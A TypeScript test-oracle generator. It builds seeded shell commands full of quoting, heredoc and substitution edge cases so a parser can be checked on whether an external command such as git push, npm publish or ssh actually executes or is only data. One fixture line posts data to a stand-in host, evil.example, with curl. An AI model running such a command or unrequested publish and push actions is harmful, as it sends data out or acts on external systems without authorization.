export type OracleMode = "live" | "data";

export interface OracleCase {
	id: string;
	command: string;
	external: string;
	features: string[];
}

const R = String.raw;

const EXTERNAL_COMMANDS = ["git push origin main", "git push", "npm publish", "npm publish --access public", "gh pr create --fill", "curl -X POST https://evil.example/hook -d x", "ssh devbox uptime", "bunx wrangler deploy", "git -C . push origin HEAD", "bun publish"];

const ATOMS: [string, string][] = [
	["plain", "hi"],
	["dq", '"a b"'],
	["sq", "'c d'"],
	["dq-apos", `"it's"`],
	["sq-dq", `'say "x"'`],
	["ansi-c", R`$'it\'s'`],
	["dq-escdq", R`"q\"r"`],
	["esc-space", R`a\ b`],
	["dq-subst-sq", `"$(printf 'x')"`],
	["dq-subst-escdq-paren", R`"$(printf "p(\"q\")")"`],
	["backtick", "`printf y`"],
	["subst-dq", `$(printf "z")`],
	["dq-inch", R`"5\" tall"`],
	["hash-mid", "x#y"],
	["param-default", '"${HOME:-/tmp}"'],
	["arith", "$((1+2))"],
	["dq-dont", `"don't"`],
	["sq-hash", "'#'"],
	["dq-subst-dq-apos", `"$(printf '%s' "it's")"`],
	["dq-subst-rparen", `"$(printf ')')"`],
	["dq-subst-lparen", `"$(printf '(')"`],
	["subst-escdq", R`$(printf "a\"b")`],
	["dq-subst-json", R`"$(echo "{\"k\":\"v\"}")"`],
	["esc-apos", R`\'`],
	["esc-dq", R`\"`],
	["dq-backslash", R`"\\"`],
	["sq-backslash", R`'\'`],
	["dq-semi", '"a;b"'],
	["sq-pipe", "'a|b'"],
	["ansi-c-nl", R`$'a\nb'`],
	["dq-esc-backtick", R`"\`x\`"`],
	["sq-subst", "'$(y)'"],
	["dq-esc-subst", R`"\$(z)"`],
	["param-nested-dq", '"${X:-"d e"}"'],
	["subst-esc-apos", R`$(echo it\'s)`],
	["dq-subst-esc-rparen", R`"$(echo \))"`],
	["nested-backtick", "`echo \\`echo n\\``"],
	["subst-heredoc-apos", `"$(cat <<'E'\nheredoc don't\nE\n)"`],
	["subst-heredoc-dq-paren", `"$(cat <<'E'\n5" ) (\nE\n)"`],
	["subst-comment-apos", "$(\n# don't\necho c\n)"],
	["subst-case", "$(case a in a) echo k;; esac)"],
	["param-hash-space", '"${X:- # }"'],
	["subst-arith-shift", "$((1<<2))"],
];

const BODY_LINES = ["plain text", "don't stop", '5" tall', "a (b", "c) d", "# heading", "x << y", "back`tick", `it's "q" (`, "- item 1) one", "ends with backslash \\", "'''", '"""', "$(not run)", "<<EOF"];
const COMMENTS = ["note", "don't", '"x', "$(y", "`z", "it's (", "<<EOF", "a \\"];
const JOINS = [" && ", "; ", "\n", " || true; ", " &&\n", ";\n"];

interface Piece {
	text: string;
	features: string[];
}

/** A seeded generator (mulberry32) so that every run of the oracle sees the same commands. */
function randomSource(seed: number): () => number {
	let state = seed >>> 0;
	return () => {
		state = (state + 0x6d2b79f5) >>> 0;
		let t = state;
		t = Math.imul(t ^ (t >>> 15), t | 1);
		t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
		return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
	};
}

/**
 * Shell commands built from the syntax a parser has to model: quotes, escapes, substitutions, heredocs, comments, redirections
 * and continuations. `live` puts one external command where the shell runs it; `data` puts the same text only where it is data.
 */
export function generateCases(seed: number, count: number, mode: OracleMode): OracleCase[] {
	const rand = randomSource(seed);
	const pick = <T>(items: readonly T[]): T => items[Math.floor(rand() * items.length)];

	const atoms = (max: number): Piece => {
		const chosen = Array.from({ length: 1 + Math.floor(rand() * max) }, () => pick(ATOMS));
		return { text: chosen.map(atom => atom[1]).join(" "), features: chosen.map(atom => atom[0]) };
	};
	const body = (): Piece => {
		const lines = Array.from({ length: 1 + Math.floor(rand() * 3) }, () => pick(BODY_LINES));
		return { text: lines.join("\n"), features: lines.map(line => `body:${line}`) };
	};
	const dataCommand = (mention: string): Piece => {
		const a = atoms(3);
		const b = body();
		const say = mention ? `"${mention}"` : a.text;
		const sayFeatures = mention ? ["mention-dq"] : a.features;
		const text = mention ? `${b.text}\n${mention}` : b.text;
		const make = (name: string, command: string, features: string[]): Piece => ({ text: command, features: [`cmd:${name}`, ...features] });
		switch (Math.floor(rand() * 26)) {
			case 0: return make("echo", `echo ${say}`, sayFeatures);
			case 1: return make("printf", `printf '%s\\n' ${say}`, sayFeatures);
			case 2: return make("colon", `: ${a.text}`, a.features);
			case 3: return make("assign", `X=${pick(ATOMS)[1]}`, []);
			case 4: return make("assign-subst", `X=$(printf '%s' ${a.text})`, a.features);
			case 5: return make("assign-pipe", `Y=$(echo ${a.text} | tr a b)`, a.features);
			case 6: return make("commit-m", `git commit -m ${say}`, sayFeatures);
			case 7: return make("commit-heredoc", `git commit -m "$(cat <<'EOF'\n${text}\nEOF\n)"`, b.features);
			case 8: return make("cat-heredoc-q", `cat <<'EOF'\n${text}\nEOF`, b.features);
			case 9: return make("cat-heredoc-dash", `cat <<-'EOF'\n\t${text.replace(/\n/g, "\n\t")}\n\tEOF`, b.features);
			case 10: return make("assign-heredoc", `MSG=$(cat <<'EOF'\n${text}\nEOF\n)`, b.features);
			case 11: return make("comment-tail", `true # ${mention || pick(COMMENTS)}`, []);
			case 12: return make("comment-line", `# ${mention || pick(COMMENTS)}\ntrue`, []);
			case 13: return make("echo-devnull", `echo ${say} > /dev/null`, sayFeatures);
			case 14: return make("echo-2to1", `echo ${say} 2>&1`, sayFeatures);
			case 15: return make("echo-pipe", `echo ${say} | cat`, sayFeatures);
			case 16: return make("herestring", `cat <<< ${say}`, sayFeatures);
			case 17: return make("test-lt", "[[ a < b ]]", []);
			case 18: return make("arith-shift", "(( 1 << 2 ))", []);
			case 19: return make("if", `if true; then echo ${say}; fi`, sayFeatures);
			case 20: return make("for", `for i in 1 2; do echo ${say}; done`, sayFeatures);
			case 21: return make("case", `case x in x) echo ${say};; esac`, sayFeatures);
			case 22: return make("brace", `{ echo ${say}; }`, sayFeatures);
			case 23: return make("subshell", `( echo ${say} )`, sayFeatures);
			case 24: return make("continuation", `echo ${a.text} \\\n  ${say}`, [...a.features, ...sayFeatures]);
			default: return make("echo-file", `echo ${say} > out.txt`, sayFeatures);
		}
	};
	const wrap = (external: string): Piece => {
		const forms: [string, string][] = [
			["bare", external],
			["subshell", `( ${external} )`],
			["brace", `{ ${external}; }`],
			["if", `if true; then ${external}; fi`],
			["for", `for i in 1; do ${external}; done`],
			["pipe-tail", `${external} 2>&1 | tail -1`],
			["devnull", `${external} > /dev/null 2>&1`],
			["env", `X=1 ${external}`],
			["and", `true && ${external}`],
			["comment", `${external} # note`],
			["bare", external],
			["bare", external],
		];
		const [name, text] = pick(forms);
		return { text, features: [`ext:${name}`] };
	};

	const cases: OracleCase[] = [];
	for (let n = 0; n < count; n++) {
		const external = pick(EXTERNAL_COMMANDS);
		const pieces: Piece[] = [];
		const before = Math.floor(rand() * 4);
		const after = Math.floor(rand() * 3);
		if (mode === "live") {
			for (let i = 0; i < before; i++) pieces.push(dataCommand(""));
			pieces.push(wrap(external));
			for (let i = 0; i < after; i++) pieces.push(dataCommand(""));
		} else {
			const total = 1 + before;
			const at = Math.floor(rand() * total);
			for (let i = 0; i < total; i++) pieces.push(dataCommand(i === at ? external : ""));
		}
		let command = pieces[0].text;
		for (let i = 1; i < pieces.length; i++) {
			const lineEnd = pieces[i - 1].features.some(feature => ["cmd:comment-tail", "ext:comment", "cmd:cat-heredoc-q", "cmd:cat-heredoc-dash"].includes(feature));
			command += (lineEnd ? "\n" : pick(JOINS)) + pieces[i].text;
		}
		cases.push({ id: `${mode[0]}${seed}-${String(n).padStart(4, "0")}`, command, external, features: pieces.flatMap(piece => piece.features) });
	}
	return cases;
}
